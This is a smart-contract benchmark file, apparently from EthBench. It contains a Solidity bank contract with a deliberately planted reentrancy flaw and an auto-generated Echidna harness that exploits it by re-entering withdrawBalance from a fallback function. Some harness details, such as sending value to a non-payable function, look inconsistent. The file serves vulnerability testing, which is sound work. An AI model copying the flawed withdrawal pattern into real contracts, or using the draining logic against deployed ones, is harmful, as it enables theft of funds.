/*
 * @source: https://github.com/seresistvanandras/EthBench/blob/master/Benchmark/Simple/reentrant.sol
 * @author: -
 * @vulnerable_at_lines: 21
 */

pragma solidity ^0.4.0;
contract EtherBank{
    mapping (address => uint) userBalances;
    function getBalance(address user) constant returns(uint) {  
		return userBalances[user];
	}

	function addToBalance() {  
		userBalances[msg.sender] += msg.value;
	}

	function withdrawBalance() {  
		uint amountToWithdraw = userBalances[msg.sender];
        // <yes> <report> REENTRANCY
		if (!(msg.sender.call.value(amountToWithdraw)())) { throw; }
		userBalances[msg.sender] = 0;
	}    
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    EtherBank public bank;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        bank = new EtherBank();
        // Ensure addToBalance is payable
        address(bank).call.value(1 ether)(bytes4(keccak256("addToBalance()"))); // attacker deposits 1 ETH
        deposited = 1 ether;
        // Force-fund the bank with additional ETH via a selfdestructing contract
        (new ForceFund).value(4 ether)(bank);
    }

    function attack() public {
        bank.withdrawBalance();
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(bank).balance >= 1 ether) {
            bank.withdrawBalance(); // re-enter before balance is decremented
        }
    }
}

contract ForceFund {
    constructor(EtherBank target) public payable {
        selfdestruct(target);
    }

    function() public payable {}
}
